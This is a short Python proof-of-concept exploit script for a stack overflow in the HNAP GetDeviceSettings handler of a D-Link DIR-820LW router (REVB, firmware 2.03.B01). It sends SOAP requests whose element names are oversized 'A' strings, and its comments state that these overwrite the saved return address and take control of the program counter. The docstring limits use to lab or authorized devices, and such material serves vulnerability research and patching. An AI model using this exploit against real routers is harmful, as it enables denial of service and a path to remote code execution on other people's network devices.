#!/usr/bin/env python3
"""D-Link DIR-820LW REVB 2.03.B01 - HNAP GetDeviceSettings stack overflow.

Sends a control request and an overflowing element name.  Only use against a lab
instance or a device you own / are authorized to test.
"""
import http.client
import sys

HOST, PORT = (sys.argv[1], int(sys.argv[2])) if len(sys.argv) > 2 else ("192.168.0.1", 80)
ACTION = "http://purenetworks.com/HNAP1/GetDeviceSettings"


def send(elem_name):
    body = ('<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
            f"<soap:Body><{elem_name}></{elem_name}></soap:Body></soap:Envelope>").encode()
    c = http.client.HTTPConnection(HOST, PORT, timeout=10)
    c.request("POST", "/HNAP1/?", body, {
        "SOAPACTION": f'"{ACTION}"',
        "Content-Type": "text/xml",
        "Content-Length": str(len(body)),
    })
    r = c.getresponse()
    data = r.read()
    print(f"element_len={len(elem_name):5d} status={r.status} bytes={len(data)}")
    c.close()


if __name__ == "__main__":
    send("GetDeviceSettings")      # control
    send("A" * 264)                # saved return address overwritten
    send("A" * 1024)               # pc = ra = 0x41414141 in the lab run
